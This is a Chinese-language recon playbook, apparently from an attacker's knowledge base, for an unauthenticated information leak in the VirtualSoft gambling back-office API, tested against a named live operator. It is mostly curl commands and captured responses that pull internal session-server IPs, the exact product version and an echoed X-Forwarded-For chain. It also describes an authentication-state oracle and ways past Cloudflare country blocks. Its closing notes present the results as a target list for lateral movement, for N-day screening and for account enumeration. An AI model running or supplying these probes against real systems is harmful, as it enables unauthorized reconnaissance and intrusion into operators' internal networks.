# VirtualSoft 后台 API 全局错误封套未鉴权信息泄露

## 适用面 / 前置
- 产品：VirtualSoft 白标博彩后台（Webix SPA + `backofficeapi.<brand>.com`，多品牌共用同一套二开代码；`PartnerLogin` 0-22 区分品牌）。
- 影响版本：实测 **Virtualsoft - v8.1.0**（版本号由接口自曝，不靠猜）。
- 前置：能从公网访问 `backofficeapi.<brand>.com`（Cloudflare 前置，正常地区出口即可），**无需账号 / Cookie / x-token**。
- 影响面：错误封套把内部信息写进正常 200 响应体，属 CWE-209/CWE-200。泄露内网会话服务器坐标与精确版本，直接支撑内网定位、版本级 Nday 筛选、日志注入面确认。

## 全局错误封套形态
```json
{"HasError":true,"AlertType":"danger","AlertMessage":"f","CodeError":20000,"SS":"192.168.68.251"}
```
- `CodeError=20000`：前端错误表语义「会话失效 / 未登录」（见 kb id=1485 的 myapp.js 错误码表）。
- `SS`：后端会话服务器（Session Server）内网地址 —— 这是本条的核心泄露点。
- 路由不存在时不是 20000，而是 `AlertMessage2` 带出调用方 IP 链。

## 判据 1：受保护方法 → SS 内网 IP 池（主判据）
```bash
for i in 1 2 3; do
  curl -sS --noproxy '*' https://backofficeapi.<brand>.com/Menus/GetMenuUser; echo
done
```
实测（ecuabet，2026-11-12）连续三次：
```json
{"HasError":true,"AlertType":"danger","AlertMessage":"f","CodeError":20000,"SS":"192.168.68.251"}
{"HasError":true,"AlertType":"danger","AlertMessage":"f","CodeError":20000,"SS":"192.168.68.234"}
{"HasError":true,"AlertType":"danger","AlertMessage":"f","CodeError":20000,"SS":"192.168.68.99"}
```
换端点后 SS 变化（`GET /Select/BanksSelect` → `192.168.68.234`），说明是**内网服务器池**而非写死的单值。判定成立条件：`CodeError=20000` 且 `SS` 为 RFC1918 地址。

## 判据 2：匿名取产品精确版本
```bash
curl -sS --noproxy '*' -X POST \
  -H 'Content-Type: application/json' --data '' \
  https://backofficeapi.<brand>.com/en/Account/CheckAuthentication
```
```json
{"HasError":true,"AlertType":"danger","AlertMessage":"f","ModelErrors":[],
 "Data":{"AuthenticationStatus":0,"PermissionList":[],"Version":"Virtualsoft - v8.1.0"}}
```
- `AuthenticationStatus:0` + `PermissionList:[]` = 确认匿名未登录状态；
- `Version` = 精确产品版本，可直接拿去比对 VirtualSoft 各版本变更做 Nday 筛选，避免在版本号上盲猜。

## 判据 3：错误封套原样回显 X-Forwarded-For
```bash
curl -sS --noproxy '*' -H 'X-Forwarded-For: 203.0.113.7' \
  'https://backofficeapi.<brand>.com/Setting/GetCurrencies?x=1'
```
```json
{"HasError":true,"AlertType":"danger","AlertMessage":"f",
 "AlertMessage2":"203.0.113.7,179.49.50.67, 162.158.78.219"}
```
- 注入的 `203.0.113.7` 被原样拼进回显链，后两段是真实出口/CF 边缘；
- 可作日志注入 / 来源伪造 / 后端 IP 信任链判断的探针；也用于确认「这个错误分支是路由不存在，不是鉴权失败」。

## 全局性验证
在 `Select` / `Setting` / `Client` / `UserManagement` / `Report` / `ApiMkt` 等 **55 个模块**的受保护方法抽样，响应形态完全一致 → 属于全局错误封套中间件行为，任选一个入口即可复现，不必逐个模块撞。

## 顺带拿到的东西：方法级鉴权 oracle
同一个封套天然区分三态：
1. `CodeError=20000` + `SS` → 该方法存在且受保护（需要 x-token 会话）；
2. `Data` 非空 / `AuthenticationStatus` 有值 → 该方法**匿名可达**，优先深挖；
3. `AlertMessage2` 非空 → 路由不存在（路径/模块名写错），不要误判为鉴权拦截。

## 失败排查
- 出口被 Cloudflare `error code: 1009`（国家封禁）→ 换出口；或从 Wayback 取 `admin.<brand>.com/codebase-<ver>/myapp.js` 还原端点表与错误码（见 kb id=1485）。
- 方法名大小写 / 模块前缀写错 → 404 或落到路由不存在分支；端点表以 `geturlApi()` 列表为准。
- 未加 `--noproxy '*'` → 本地代理返回 5xx/9B 页面，看起来像「无泄露」，实为代理污染。
- 伪造 token（`alg=none` JWT、`base64({"id":1})`）无效，会话是服务端不透明 token，别在 JWT 上耗时间。

## 复用注意
`SS` 是内网坐标（RFC1918 私网段），可直接用于内网横向的目标清单；版本号用于版本级漏洞筛选；XFF 回显可用于日志注入面确认。登录接口有锁定错误码（ERROR30001），用户名枚举（30002 vs 30003）会给真实账号触发锁号，做账号枚举前先评估影响。